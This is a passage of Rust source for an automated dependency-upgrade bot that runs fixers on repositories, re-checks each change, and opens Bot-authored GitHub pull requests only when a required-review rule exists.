const APP_TRAILER: &str = "Vuln-Sentinel-Pushed-By: app";

/// Whether the rebuilt branch has the same tree as the remote fix branch, and the
/// remote head was pushed by the App (carries the trailer).
async fn same_as_remote_app_push(dir: &Path, remote: &str, branch: &str, auth: &[(&str, String)]) -> bool {
    if sh_env(dir, "git", &["fetch", "--quiet", "--depth", "1", remote, branch], auth).await.is_err() {
        return false;
    }
    let tree = |r: &'static str| async move { sh(dir, "git", &["rev-parse", r]).await.map(|s| s.trim().to_string()) };
    let (Ok(local), Ok(remote)) = (tree("HEAD^{tree}").await, tree("FETCH_HEAD^{tree}").await) else { return false };
    let msg = sh(dir, "git", &["log", "-1", "--format=%B", "FETCH_HEAD"]).await.unwrap_or_default();
    local == remote && msg.contains(APP_TRAILER)
}

/// Repositories with open findings, least-attempted first (then by name), so every
/// repository gets a turn instead of always the alphabetically first ones.
fn repo_order(items: &[&Tracked]) -> Vec<String> {
    let mut tries: BTreeMap<&str, u32> = BTreeMap::new();
    for t in items.iter().filter(|t| matches!(t.status, Status::Open | Status::FixProposed) && !t.accepted) {
        let e = tries.entry(t.finding.repo.as_str()).or_insert(u32::MAX);
        *e = (*e).min(t.fix_attempts);
    }
    let mut v: Vec<(u32, &str)> = tries.into_iter().map(|(r, n)| (n, r)).collect();
    v.sort();
    v.into_iter().map(|(_, r)| r.to_string()).collect()
}

/// True if the lockfile still holds the package at any version below the target.
/// `go get pkg@v` and npm/yarn/pnpm overrides pin exactly: bumping a package the
/// branch already has newer would downgrade it, and its dependents with it.
fn below_target(root: &Path, file: &str, g: &Group) -> bool {
    let Ok(c) = std::fs::read_to_string(root.join(file)) else { return true };
    let Ok(deps) = lockfiles::parse(file, &c) else { return true };
    deps.iter().any(|d| {
        d.name.eq_ignore_ascii_case(&g.package)
            && compat_line(&g.ecosystem, &d.version) == g.line
            && cmp_versions(&d.version, &g.target) == Ordering::Less
    })
}

#[cfg(test)]
pub async fn run(gh: &GitHub, state: &mut State, repos: &HashMap<String, Repo>, cfg: &FixCfg) -> Result<FixStats> {
    run_stage(gh, state, repos, cfg, Stage::Both).await
}

/// Which half of fixing this process does. Splitting them keeps the write token
/// away from the machine that runs repository code.
#[derive(Clone, Copy)]
pub enum Stage<'a> {
    /// Run the fixers and push in one process.
    Both,
    /// Run the fixers and write bundles; nothing is written to GitHub.
    Build(&'a Path),
    /// Push what a `Build` stage wrote; no repository code runs.
    Push(&'a Path),
}

impl Stage<'_> {
    /// The split run holds the hand-over to the rules of `verify`, and leaves the
    /// formats without a rule to a person. `Both` does neither.
    fn is_split(self) -> bool {
        !matches!(self, Stage::Both)
    }
}

pub async fn run_stage(gh: &GitHub, state: &mut State, repos: &HashMap<String, Repo>, cfg: &FixCfg, stage: Stage<'_>) -> Result<FixStats> {
    let mut stats = FixStats::default();
    if cfg.bot_authored_only && !cfg.dry_run && cfg.reviewers.is_empty() {
        bail!("--fix-reviewers is required: the App must not open a pull request that nobody is asked to review");
    }
    let items: Vec<Tracked> = state.unresolved().cloned().collect();
    let refs: Vec<&Tracked> = items.iter().filter(|t| cfg.packages.is_empty() || cfg.packages.contains(&t.finding.package)).collect();
    for name in &repo_order(&refs) {
        // Only repositories we actually try to fix count against the budget, so repos
        // whose findings are all unfixable or exhausted cannot starve the others.
        if stats.repos_attempted >= cfg.max_repos {
            break;
        }
        let Some(repo) = repos.get(name) else {
            tracing::warn!("fix {name}: repository not in the accessible repository list; skipped");
            continue;
        };
        if repo.archived || repo.can_push == Some(false) {
            tracing::warn!("fix {name}: archived or token lacks push permission; skipped");
            continue;
        }
        let (mut groups, unfixable, majors) = groups_for(name, &refs, cfg.max_attempts, stage.is_split());
        // The split run cuts the list as it goes, where it knows which groups are
        // refused: those take no place.
        if !stage.is_split() || cfg.dry_run {
            groups.truncate(cfg.max_groups_per_repo);
        }
        if !cfg.dry_run {
            for k in &unfixable {
                note_group(state, k, "No fixed release is published yet.".into());
            }
            for (key, note) in &majors {
                if let Some(t) = state.findings.get_mut(key) {
                    t.note = Some(note.clone());
                }
            }
        }
        if groups.is_empty() {
            continue;
        }
        // The merge gate is the repository's own rule. Without it the App proposes
        // nothing, and the repository takes no place in this run's budget.
        if cfg.bot_authored_only && !cfg.dry_run {
            if let Err(e) = require_approval_rule(gh, name, &repo.default_branch).await {
                tracing::error!("fix {name}: {e:#}");
                stats.errors += 1;
                continue;
            }
        }
        stats.repos_attempted += 1;
        if cfg.dry_run {
            for g in &groups {
                tracing::info!(
                    "[dry-run] {name}: bump {} {} → {} in {:?}",
                    g.ecosystem,
                    g.package,
                    g.target,
                    g.files.keys().collect::<Vec<_>>()
                );
            }
            continue;
        }
        let done = match stage {
            Stage::Both => fix_repo(gh, state, repo, groups, cfg, &mut stats, None).await,
            Stage::Push(dir) => fix_repo(gh, state, repo, groups, cfg, &mut stats, Some(dir)).await,
            Stage::Build(dir) => match build(gh, repo, &groups, cfg, true).await {
                Ok(bundle) => bundle.write(dir, name),
                Err(e) => Err(e),
            },
        };
        match done {
            Ok(()) => {}
            Err(e) => {
                tracing::error!("fix {name}: {e:#}");
                stats.errors += 1;
            }
        }
    }
    Ok(stats)
}

async fn require_approval_rule(gh: &GitHub, repo: &str, base: &str) -> Result<()> {
    let rules: Vec<Value> = gh
        .get(&format!("/repos/{repo}/rules/branches/{}", crate::github::encode_ref(base)))
        .await
        .context("cannot read the branch rules")?;
    let gated =
        rules.iter().any(|r| r["type"] == "pull_request" && r["parameters"]["required_approving_review_count"].as_u64().unwrap_or(0) >= 1);
    if !gated {
        bail!("no rule requires an approving review on {base}; no fix PR opened");
    }
    Ok(())
}

async fn fix_repo(
    gh: &GitHub,
    state: &mut State,
    repo: &Repo,
    groups: Vec<Group>,
    cfg: &FixCfg,
    stats: &mut FixStats,
    handed_over: Option<&Path>,
) -> Result<()> {
    let name = &repo.full_name;
    // Read first: without the fix job's output nothing on GitHub is touched.
    let handed_over = handed_over.map(|dir| Bundle::read(dir, name)).transpose()?;
    let split = handed_over.is_some();
    let owner = name.split('/').next().unwrap_or_default();
    let open_prs: Vec<Value> =
        gh.get(&format!("/repos/{name}/pulls?head={owner}:{}&state=open", crate::github::encode_ref(&cfg.branch))).await?;
    let mut existing = open_prs.into_iter().next();
    let by_person = cfg.bot_authored_only && existing.as_ref().is_some_and(|p| p["user"]["type"].as_str() != Some("Bot"));
    if by_person && !cfg.close_legacy_prs {
        // It holds the fix branch, and what happens to it is the owner's decision.
        tracing::warn!("fix {name}: a fix PR opened by a person is open on {}; left untouched", cfg.branch);
        for t in state.findings.values_mut().filter(|t| &t.finding.repo == name && t.status == Status::Open) {
            t.note = Some("A fix pull request opened by a person is still open; no new one is opened while it is.".into());
        }
        stats.repos_attempted = stats.repos_attempted.saturating_sub(1);
        return Ok(());
    }
    if by_person {
        let legacy = existing.take().unwrap_or_default();
        let n = legacy["number"].as_u64().context("fix PR has no number")?;
        tracing::warn!("fix {name}: closing #{n} by {} on {}; replacing with a Bot-authored PR", legacy["user"]["login"], cfg.branch);
        let note = "Superseded: vuln-sentinel now opens fix PRs as its GitHub App so a human can review and approve them. A Bot-authored PR replaces this one.";
        crate::ticket::comment_once(gh, &format!("/repos/{name}/issues/{n}"), note).await?;
        gh.patch(&format!("/repos/{name}/pulls/{n}"), &json!({"state": "closed"})).await?;
    }
    // Server-side auto-merge would not wait for the required reviewers.
    if let Some(pr) = &existing {
        disable_auto_merge(gh, pr).await?;
    }
    let bundle = match handed_over {
        Some(bundle) => bundle,
        None => build(gh, repo, &groups, cfg, false).await?,
    };
    publish(gh, state, repo, groups, bundle, existing, cfg, stats, split).await
}

/// Clone the default branch and run the fixers on it. This runs repository code,
/// and needs no more than read access.
async fn build(gh: &GitHub, repo: &Repo, groups: &[Group], cfg: &FixCfg, narrow: bool) -> Result<Bundle> {
    let name = &repo.full_name;
    let dir = cfg.workdir.join(name.replace('/', "__"));
    let _ = std::fs::remove_dir_all(&dir);
    let _ = std::fs::remove_dir_all(fixer_home());
    std::fs::create_dir_all(&cfg.workdir)?;
    // Always rebuild from the default branch and re-apply every fix, so the App is
    // the fix branch's only pusher: an approval from the owner counts only when
    // someone else pushed last, and old branches carry commits pushed with a personal token.
    let url = gh.git_url(name);
    let auth = git_auth(gh.token());
    let clone = ["clone", "--quiet", "--depth", "1", "--branch", &repo.default_branch, &url, &dir.display().to_string()];
    sh_env(&cfg.workdir, "git", &clone, &auth).await?;
    let (author, email) = commit_identity(cfg.bot_authored_only);
    sh(&dir, "git", &["config", "user.name", author]).await?;
    sh(&dir, "git", &["config", "user.email", email]).await?;
    let mut bundle = Bundle { base_sha: sh(&dir, "git", &["rev-parse", "HEAD"]).await?.trim().to_string(), ..Default::default() };
    // A fixer that hangs must not cost the job its bundle: `fix-build` stops in
    // time, and what finished is handed over.
    let deadline = tokio::time::Instant::now() + cfg.build_budget;
    // Listed before any fixer runs: one that is stopped leaves the clone half changed.
    let planned: Vec<(String, String, String)> = groups
        .iter()
        .flat_map(|g| g.files.keys().map(move |file| (g, file)))
        .filter(|(g, file)| below_target(&dir, file, g))
        .map(|(g, file)| (g.key.clone(), g.line.clone(), file.clone()))
        .collect();
    let mut slots = 0;
    let mut cut_off = false;
    'groups: for g in groups {
        if narrow && slots == cfg.max_groups_per_repo {
            break;
        }
        let mut takes_slot = false;
        for (file, old) in &g.files {
            if !below_target(&dir, file, g) {
                // Already at or above the target: bumping would downgrade.
                tracing::info!("{name}: {} already >= {} in {file}; skipping", g.package, g.target);
                continue;
            }
            let id = (g.key.clone(), g.line.clone(), file.clone());
            if let Some(why) = linked_manifest(&dir, file) {
                tracing::warn!("{name}: {file} skipped: {why}");
                bundle.why.insert(id, why);
                bundle.steps.push(Step { key: g.key.clone(), line: g.line.clone(), file: file.clone(), files: Vec::new() });
                takes_slot = true;
                continue;
            }
            let started = tokio::time::Instant::now();
            let run = upgrade(gh, &dir, g, file, old, narrow, cfg.max_go.as_deref());
            let done = if narrow { tokio::time::timeout_at(deadline, run).await } else { Ok(run.await) };
            let Ok(done) = done else {
                tracing::warn!("{name}: out of time at {} in {file}; the other upgrades wait", g.package);
                // One that had most of the time to itself would never finish, and
                // would hold up what follows every day: it counts as failed.
                if started.elapsed() * 2 >= cfg.build_budget {
                    tracing::warn!("{name}: {} in {file} did not finish in time and counts as failed", g.package);
                    bundle.steps.push(Step { key: g.key.clone(), line: g.line.clone(), file: file.clone(), files: Vec::new() });
                }
                bundle.unfinished.push(id);
                cut_off = true;
                break 'groups;
            };
            match done? {
                Ok((files, accepted)) => {
                    takes_slot |= accepted;
                    if !bundle.has_room(&files) {
                        tracing::warn!("{name}: the bundle is full; the other upgrades wait");
                        cut_off = true;
                        break 'groups;
                    }
                    bundle.steps.push(Step { key: g.key.clone(), line: g.line.clone(), file: file.clone(), files });
                }
                Err(why) => {
                    bundle.why.insert(id, why);
                    bundle.steps.push(Step { key: g.key.clone(), line: g.line.clone(), file: file.clone(), files: Vec::new() });
                    takes_slot = true;
                }
            }
        }
        slots += usize::from(takes_slot);
    }
    // What the push job must not take for "no longer needed".
    if cut_off {
        for id in planned {
            let handed = bundle.steps.iter().any(|s| (&s.key, &s.line, &s.file) == (&id.0, &id.1, &id.2));
            if !handed && !bundle.unfinished.contains(&id) {
                bundle.unfinished.push(id);
            }
        }
    }
    #[cfg(test)]
    if let Some(act) = AFTER_FIXERS.get() {
        act(&dir);
    }
    let _ = std::fs::remove_dir_all(&dir);
    Ok(bundle)
}

/// The files one upgrade changes, and whether the push job would accept them,
/// or why it failed. The clone keeps only an accepted change when `narrow`.
type Upgraded = std::result::Result<(Vec<(String, Option<Vec<u8>>)>, bool), String>;

#[allow(clippy::too_many_arguments)]
async fn upgrade(gh: &GitHub, dir: &Path, g: &Group, file: &str, old: &[String], narrow: bool, max_go: Option<&str>) -> Result<Upgraded> {
    #[cfg(test)]
    if let Some((_, time)) = SLOW.get().into_iter().flatten().find(|(p, _)| *p == g.package) {
        if let Some(content) = HALFWAY.get() {
            std::fs::write(dir.join(file), content)?;
        }
        tokio::time::sleep(Duration::from_secs(*time)).await;
    }
    let before = lines_in(dir, file, g);
    let mut res = apply(dir, file, g, old, max_go).await;
    if res.is_ok() && !same_lines(&before, &lines_in(dir, file, g)) {
        res = Err(anyhow::anyhow!("the package manager changed which major versions of {} are installed", g.package));
    }
    let ok = !still_vulnerable(dir, file, g, old);
    let changed = !sh(dir, "git", &["status", "--porcelain"]).await?.trim().is_empty();
    // The branch is rebuilt from the default branch, so we never continue a PR's branch.
    if outcome(res.is_ok(), ok, changed, false) != Outcome::Commit {
        let why = match res {
            Err(e) => format!("{e:#}"),
            Ok(()) => "the upgrade did not remove the vulnerable version (version constraint conflict)".into(),
        };
        sh(dir, "git", &["reset", "-q", "--hard"]).await?;
        sh(dir, "git", &["clean", "-qfd"]).await?;
        return Ok(Err(why));
    }
    sh(dir, "git", &["add", "-A"]).await?;
    sh(dir, "git", &["commit", "-q", "-m", &commit_message(g, file)]).await?;
    let files = match carry(dir).await {
        Ok(files) => files,
        Err(e) => {
            sh(dir, "git", &["reset", "-q", "--hard", "HEAD~1"]).await?;
            return Ok(Err(format!("{e:#}")));
        }
    };
    let mut accepted = false;
    // The next upgrade starts from what the push job will accept: a change it
    // refuses is handed over, not kept.
    if narrow {
        sh(dir, "git", &["reset", "-q", "--hard", "HEAD~1"]).await?;
        let step = Step { key: g.key.clone(), line: g.line.clone(), file: file.to_string(), files: files.clone() };
        if accept_step(gh, dir, &step, g, file, old, max_go).await.is_ok() {
            apply_step(dir, &step).await?;
            sh(dir, "git", &["commit", "-q", "-m", &commit_message(g, file)]).await?;
            accepted = true;
        }
    }
    Ok(Ok((files, accepted)))
}

fn upgrade_label(g: &Group, file: &str) -> String {
    format!("{} to {} in {}", code(&g.package), code(&g.target), code(file))
}

const NOT_PUBLISHED: &str = "made, but not published";

/// One line of the job summary. Anything that looks like an address is left out:
/// the reasons quote lock files, which can name private hosts.
fn report_line(repo: &str, upgrade: &str, why: Option<&str>, kept: bool) -> String {
    static ADDRESS: std::sync::OnceLock<regex::Regex> = std::sync::OnceLock::new();
    let address =
        ADDRESS.get_or_init(|| regex::Regex::new(r#"[A-Za-z][A-Za-z0-9+.-]*://[^\s"'`|]*|[^\s"'`|]+@[^\s"'`|:]+:[^\s"'`|]+"#).unwrap());
    let outcome = match why {
        // Until the pull request has it.
        None if kept => NOT_PUBLISHED.to_string(),
        None => "not claimed: a later upgrade undid it".to_string(),
        Some(why) => code(&address.replace_all(why, "(address)").split_whitespace().collect::<Vec<_>>().join(" ")),
    };
    format!("- `{repo}` {upgrade}: {outcome}")
}

fn commit_message(g: &Group, file: &str) -> String {
    let (package, target, file) = (plain(&g.package), plain(&g.target), plain(file));
    format!("fix(deps): bump {package} to {target} in {file} ({} {})\n\n{APP_TRAILER}", g.ecosystem, g.severity)
}

const NEEDS_PERSON: &str = "A person is needed";

/// The note of an upgrade that is left to a person. The reason can quote what
/// the fix job handed over, so it is shown as one short piece of code.
fn needs_person(file: &str, why: &str) -> String {
    format!("{NEEDS_PERSON} for {}: {}", code(file), code(why))
}

/// What a step may change: files of the upgraded one, and in them versions only.
fn check_step(clean: &Path, step: &Step, g: &Group, file: &str, old: &[String], max_go: Option<&str>) -> Result<()> {
    let line = (lines_in(clean, file, g).len() > 1).then_some(g.line.as_str());
    let upgrade = verify::Upgrade { package: &g.package, target: &g.target, old, line, max_go };
    for (path, content) in &step.files {
        if !verify::belongs(file, path) {
            bail!("{path:?} is not part of the upgrade of {file}");
        }
        let full = plain_path(clean, path)?;
        let Some(content) = content else { bail!("{path}: an upgrade deletes no file") };
        if !full.exists() {
            bail!("{path}: an upgrade adds no file");
        }
        let before = std::fs::read_to_string(full).with_context(|| format!("reading {path}"))?;
        let after = std::str::from_utf8(content).with_context(|| format!("{path} is not text"))?;
        verify::check(path, &before, after, &upgrade)?;
    }
    Ok(())
}

/// Commit the bundle's upgrades on a clone no fixer has touched, checking each
/// one again, then push and open or update the PR. No repository code runs here.
/// [`check_step`], then the registry's word on every release the step adds to a
/// lock file. Returns those releases.
#[allow(clippy::too_many_arguments)]
async fn accept_step(
    gh: &GitHub,
    clean: &Path,
    step: &Step,
    g: &Group,
    file: &str,
    old: &[String],
    max_go: Option<&str>,
) -> Result<Vec<String>> {
    check_step(clean, step, g, file, old, max_go)?;
    let mut added = Vec::new();
    for (path, content) in &step.files {
        let (Some(content), true) = (content, verify::belongs(file, path)) else { continue };
        let before = std::fs::read_to_string(plain_path(clean, path)?)?;
        let after = std::str::from_utf8(content)?;
        added.extend(registry::check_added(gh, path, &before, after, &g.package, &g.target).await?);
    }
    Ok(added)
}

#[allow(clippy::too_many_arguments)]
async fn publish(
    gh: &GitHub,
    state: &mut State,
    repo: &Repo,
    groups: Vec<Group>,
    bundle: Bundle,
    existing: Option<Value>,
    cfg: &FixCfg,
    stats: &mut FixStats,
    split: bool,
) -> Result<()> {
    let name = &repo.full_name;
    let clean = cfg.workdir.join(format!("{}__push", name.replace('/', "__")));
    let _ = std::fs::remove_dir_all(&clean);
    let _ = std::fs::remove_dir_all(fixer_home());
    std::fs::create_dir_all(&cfg.workdir)?;
    let base = repo.default_branch.as_str();
    let url = gh.git_url(name);
    let auth = git_auth(gh.token());
    let target = clean.display().to_string();
    sh_env(&cfg.workdir, "git", &["clone", "--quiet", "--depth", "1", "--branch", base, &url, &target], &auth).await?;
    if sh(&clean, "git", &["rev-parse", "HEAD"]).await?.trim() != bundle.base_sha {
        bail!("{base} moved during the run; trying again next time");
    }
    let (author, email) = commit_identity(cfg.bot_authored_only);
    sh(&clean, "git", &["config", "user.name", author]).await?;
    sh(&clean, "git", &["config", "user.email", email]).await?;
    sh(&clean, "git", &["checkout", "-q", "-B", &cfg.branch]).await?;

    // (group key, line, lockfile) triples that were fixed and committed.
    let mut fixed: Vec<(String, String, String)> = Vec::new();
    // What became of each upgrade tried; `None` if it was made.
    let mut results: Vec<Tried> = Vec::new();
    // Releases the pushed commits add to lock files.
    let mut added: BTreeSet<String> = BTreeSet::new();
    let mut slots = 0;
    // Upgrades nothing could be asked about, and so not checked.
    let mut unanswered: BTreeSet<String> = BTreeSet::new();
    for g in &groups {
        if split && slots == cfg.max_groups_per_repo {
            break;
        }
        // Files an upgrade was tried in: only their findings use an attempt.
        let mut tried: Vec<&String> = Vec::new();
        for (file, old) in &g.files {
            if !below_target(&clean, file, g) {
                continue;
            }
            let id = (g.key.clone(), g.line.clone(), file.clone());
            let mut done = false;
            let step = bundle.steps.iter().find(|s| (&s.key, &s.line, &s.file) == (&g.key, &g.line, file));
            // The fix job hands over a step for every upgrade it got to.
            if split && step.is_none() {
                continue;
            }
            // A refused change is no attempt and no failure of the run: a person
            // takes over, and the upgrades after it are made without it.
            let checked = match step.filter(|_| split) {
                Some(step) => accept_step(gh, &clean, step, g, file, old, cfg.max_go.as_deref()).await,
                None => Ok(Vec::new()),
            };
            if let Err(e) = &checked {
                if e.downcast_ref::<registry::Unreachable>().is_some() {
                    unanswered.insert(format!("- {}", upgrade_label(g, file)));
                }
                tracing::warn!("{name}: the change for {} in {file} is left to a person: {e:#}", g.package);
                results.push((id, upgrade_label(g, file), Some(format!("refused: {e:#}"))));
                let note = needs_person(file, &format!("{e:#}"));
                for t in state.group_mut(&g.key) {
                    if t.status == Status::Open && &t.finding.file == file && in_line(&t.finding, &g.line) {
                        t.note = Some(note.clone());
                    }
                }
                continue;
            }
            tried.push(file);
            if let Some(step) = step {
                let before = lines_in(&clean, file, g);
                apply_step(&clean, step).await?;
                let ok = !still_vulnerable(&clean, file, g, old) && same_lines(&before, &lines_in(&clean, file, g));
                let changed = !sh(&clean, "git", &["status", "--porcelain"]).await?.trim().is_empty();
                if outcome(true, ok, changed, false) == Outcome::Commit {
                    sh(&clean, "git", &["commit", "-q", "-m", &commit_message(g, file)]).await?;
                    fixed.push(id.clone());
                    added.extend(checked.unwrap_or_default());
                    done = true;
                } else {
                    sh(&clean, "git", &["reset", "-q", "--hard"]).await?;
                    sh(&clean, "git", &["clean", "-qfd"]).await?;
                }
            }
            let failed = (!done).then(|| "the upgrade failed; see the log of the fix job".to_string());
            results.push((id.clone(), upgrade_label(g, file), failed));
            if !done {
                let why = bundle.why.get(&id).cloned().unwrap_or_else(|| "see the log of the fix job".into());
                let note = format!("Automatic upgrade to {} failed in {}: {}", code(&g.target), code(file), code(&why));
                for t in state.group_mut(&g.key) {
                    if t.status == Status::Open && &t.finding.file == file && in_line(&t.finding, &g.line) {
                        t.note = Some(note.clone());
                    }
                }
            }
        }
        if tried.is_empty() {
            continue;
        }
        slots += 1;
        for t in state.group_mut(&g.key) {
            if t.status == Status::Open && tried.contains(&&t.finding.file) && in_line(&t.finding, &g.line) {
                t.fix_attempts += 1;
            }
        }
        if fixed.iter().any(|(k, l, _)| k == &g.key && l == &g.line) {
            stats.groups_fixed += 1;
        } else {
            stats.groups_failed += 1;
        }
    }
    // A later bump (e.g. `go get` resolving shared golang.org/x modules) must not
    // have undone an earlier one: never claim a package fixed that fell back below target.
    fixed.retain(|(key, line, file)| {
        let g = groups.iter().find(|g| &g.key == key && &g.line == line).expect("group of a fixed key");
        let ok = !below_target(&clean, file, g);
        if !ok {
            tracing::warn!("{name}: {} fell below {} in {file} after later bumps; not claiming it fixed", g.package, g.target);
        }
        ok
    });
    // One the deadline cancelled has no step, and was not tried here.
    for id @ (key, line, file) in &bundle.unfinished {
        let Some(g) = groups.iter().find(|g| &g.key == key && &g.line == line) else { continue };
        if !results.iter().any(|(tried, ..)| tried == id) && below_target(&clean, file, g) {
            results.push((id.clone(), upgrade_label(g, file), Some("not finished before the deadline".into())));
        }
    }
    let first_line = stats.report.len();
    if !repo.private {
        for (id, upgrade, why) in &results {
            stats.report.push(report_line(name, upgrade, why.as_deref(), fixed.contains(id)));
        }
    }
    // Upgrades the open PR proposes that the fix job did not finish.
    let mut unfinished: BTreeSet<String> = BTreeSet::new();
    for id @ (key, line, file) in bundle.unfinished.iter().filter(|_| existing.is_some()) {
        let Some(g) = groups.iter().find(|g| &g.key == key && &g.line == line) else { continue };
        // Nor is one that a handed-over step lifted along the way.
        if fixed.contains(id) || !below_target(&clean, file, g) {
            continue;
        }
        // An empty step: it had the time to finish, and counts as failed.
        let failed = bundle.steps.iter().any(|s| (&s.key, &s.line, &s.file) == (key, line, file) && s.files.is_empty());
        for t in state.group_mut(key) {
            if t.status != Status::FixProposed || &t.finding.file != file || !in_line(&t.finding, line) {
                continue;
            }
            t.fix_attempts += u32::from(failed);
            if failed && t.fix_attempts >= cfg.max_attempts {
                // It would hold the PR for good: it leaves it, for a person.
                (t.status, t.pr) = (Status::Open, None);
                t.note = Some(needs_person(file, "its upgrade does not finish in time"));
            } else {
                unfinished.insert(format!("- {}", upgrade_label(g, file)));
            }
        }
    }
    // Rebuilt without these, the branch would lose upgrades.
    if let Some(pr) = existing.as_ref().filter(|_| !unanswered.is_empty() || !unfinished.is_empty()) {
        tracing::warn!("{name}: leaving the open fix PR as it is; not every upgrade could be done and checked");
        if !repo.private {
            stats.report.push(format!("- `{name}`: the open fix pull request was left as it is; the comment on it says why"));
        }
        // What was not proposed after all has used no attempt.
        let mut groups_held = BTreeSet::new();
        for (key, line, file) in &fixed {
            groups_held.insert((key, line));
            for t in state.group_mut(key) {
                if t.status == Status::Open && &t.finding.file == file && in_line(&t.finding, line) {
                    t.fix_attempts = t.fix_attempts.saturating_sub(1);
                }
            }
        }
        stats.groups_fixed -= groups_held.len();
        // The run succeeds, so say it where a person looks. Once per head and list.
        let n = pr["number"].as_u64().context("fix PR has no number")?;
        let mut note =
            format!("⚠️ vuln-sentinel has not rebuilt this pull request (head {}).", pr["head"]["sha"].as_str().unwrap_or_default());
        for (why, list) in [
            ("The package registry did not answer for these upgrades, so they cannot be checked", unanswered),
            ("The fixers stopped before these upgrades were done", unfinished),
        ] {
            if !list.is_empty() {
                note.push_str(&format!("\n\n{why}:\n{}", list.into_iter().collect::<Vec<_>>().join("\n")));
            }
        }
        note.push_str("\n\nIt is rebuilt once they can be done. If this stays, a person has to look.");
        if let Err(e) = crate::ticket::comment_once(gh, &format!("/repos/{name}/issues/{n}"), &note).await {
            tracing::warn!("{name}: cannot comment on #{n}: {e:#}");
        }
        return Ok(());
    }
    if fixed.is_empty() {
        if let Some(pr) = &existing {
            // Nothing left to put on a rebuilt branch: the old PR is stale (and may have been
            // pushed with a personal token), so close it instead of leaving it unmergeable.
            let n = pr["number"].as_u64().context("fix PR has no number")?;
            tracing::info!("{name}: rebuilt fix branch is empty; closing #{n}");
            let note = "Closing: rebuilt from the default branch, none of these upgrades are still needed or could be re-applied. \
                        vuln-sentinel's verify scan closes the issues that are resolved; a new Bot PR opens for anything still vulnerable.";
            crate::ticket::comment_once(gh, &format!("/repos/{name}/issues/{n}"), note).await?;
            gh.patch(&format!("/repos/{name}/pulls/{n}"), &json!({"state": "closed"})).await?;
            for t in state.findings.values_mut() {
                if &t.finding.repo == name && t.status == Status::FixProposed {
                    t.status = Status::Open;
                    t.pr = None;
                }
            }
        }
        return Ok(());
    }
    let mut head = sh(&clean, "git", &["rev-parse", "HEAD"]).await?.trim().to_string();
    if existing.is_some() && same_as_remote_app_push(&clean, &url, &cfg.branch, &auth).await {
        // Unchanged and last pushed by the App: pushing again would only dismiss approvals.
        tracing::info!("{name}: fix branch unchanged; not pushing");
        head = existing.as_ref().and_then(|p| p["head"]["sha"].as_str()).unwrap_or_default().to_string();
    } else {
        let refspec = format!("refs/heads/{0}:refs/heads/{0}", cfg.branch);
        sh_env(&clean, "git", &["push", "--quiet", "--force", &url, &refspec], &auth).await?;
    }
    let _ = std::fs::remove_dir_all(&clean);

    let pr: Value = match existing {
        Some(p) => {
            stats.prs_updated += 1;
            p
        }
        None => {
            stats.prs_opened += 1;
            // Opened with its full text: a run cancelled here leaves nothing half written.
            let mut preview = state.clone();
            propose(&mut preview, name, &fixed, &PrRef { number: 0, url: String::new(), auto_merge: false, review_asked: None });
            let (title, body) = pr_text(&preview, name, 0, cfg.auto_merge, &added);
            gh.post(
                &format!("/repos/{name}/pulls"),
                &json!({"title": title, "head": cfg.branch, "base": repo.default_branch, "body": body, "maintainer_can_modify": true}),
            )
            .await?
        }
    };
    for line in &mut stats.report[first_line..] {
        if let Some(upgrade) = line.strip_suffix(NOT_PUBLISHED) {
            *line = format!("{upgrade}made");
        }
    }
    let number = pr["number"].as_u64().unwrap_or(0);
    let _ = gh.post(&format!("/repos/{name}/issues/{number}/labels"), &json!({"labels": [crate::ticket::LABEL, "security"]})).await;
    let review_asked = asked_head(state, name, number);
    let pr_ref = PrRef { number, url: pr["html_url"].as_str().unwrap_or_default().to_string(), auto_merge: false, review_asked };
    propose(state, name, &fixed, &pr_ref);
    let (title, body) = pr_text(state, name, number, cfg.auto_merge, &added);
    gh.patch(&format!("/repos/{name}/pulls/{number}"), &json!({"title": title, "body": body})).await?;
    request_review_once(gh, state, name, &pr, &head, cfg).await?;
    Ok(())
}

/// Package, ecosystem, target, vulnerability count and issue number.
type Row = (String, String, String, usize, Option<u64>);

/// Record the pull request on what it upgrades, and on nothing else.
fn propose(state: &mut State, name: &str, fixed: &[(String, String, String)], pr_ref: &PrRef) {
    for t in state.findings.values_mut() {
        let proposed = fixed.iter().any(|(k, l, f)| *k == t.group() && *f == t.finding.file && in_line(&t.finding, l));
        if t.finding.repo == name && t.status == Status::FixProposed && !proposed {
            t.status = Status::Open;
            t.pr = None;
        }
    }
    for (key, line, file) in fixed {
        for t in state.group_mut(key) {
            if matches!(t.status, Status::Open | Status::FixProposed) && !t.accepted && &t.finding.file == file && in_line(&t.finding, line)
            {
                t.status = Status::FixProposed;
                t.pr = Some(pr_ref.clone());
                t.note = None;
            }
        }
    }
}

/// PR title/body listing everything the PR currently fixes.
fn pr_text(state: &State, repo: &str, number: u64, auto_merge: bool, added: &BTreeSet<String>) -> (String, String) {
    let mut rows: BTreeMap<(String, String), Row> = BTreeMap::new();
    let mut counted = BTreeSet::new();
    for t in state.findings.values() {
        if t.finding.repo != repo || t.status != Status::FixProposed || t.pr.as_ref().map(|p| p.number) != Some(number) {
            continue;
        }
        let f = &t.finding;
        let e = rows.entry((t.group(), compat_line(&f.ecosystem, &f.version))).or_insert((
            f.package.clone(),
            f.ecosystem.clone(),
            String::new(),
            0,
            t.issue.as_ref().map(|i| i.number),
        ));
        if let Some(fx) = &f.fixed {
            if e.2.is_empty() || cmp_versions(fx, &e.2) == Ordering::Greater {
                e.2 = fx.clone();
            }
        }
        if counted.insert((t.group(), compat_line(&f.ecosystem, &f.version), f.vuln_id.clone())) {
            e.3 += 1;
        }
    }
    let mut body = String::from(
        "Automated security upgrades from **vuln-sentinel**.\n\n| Package | Ecosystem | Upgrade to | Vulns fixed |\n|---|---|---|---|\n",
    );
    for (pkg, eco, target, n, _) in rows.values() {
        let _ = writeln!(body, "| {} | {eco} | {} | {n} |", code(&pkg.replace('|', " ")), code(&target.replace('|', " ")));
    }
    body.push('\n');
    for (_, _, _, _, issue) in rows.values() {
        if let Some(n) = issue {
            let _ = writeln!(body, "Related issue: #{n} (closed after a clean default-branch scan).");
        }
    }
    if !added.is_empty() {
        body.push_str("\n**New in the lock files**, each checked against the official registry:\n\n");
        // The body has a limit; a list this long is not read anyway.
        for release in added.iter().take(300) {
            let _ = writeln!(body, "- {}", code(release));
        }
        if added.len() > 300 {
            let _ = writeln!(body, "- and {} more: see the diff", added.len() - 300);
        }
    }
    let majors: BTreeSet<&str> = state
        .unresolved()
        .filter(|t| t.finding.repo == repo)
        .filter_map(|t| t.note.as_deref().filter(|n| n.starts_with(MAJOR_NOTE)))
        .collect();
    if !majors.is_empty() {
        body.push_str("\n**Not fixed here (major upgrades):**\n");
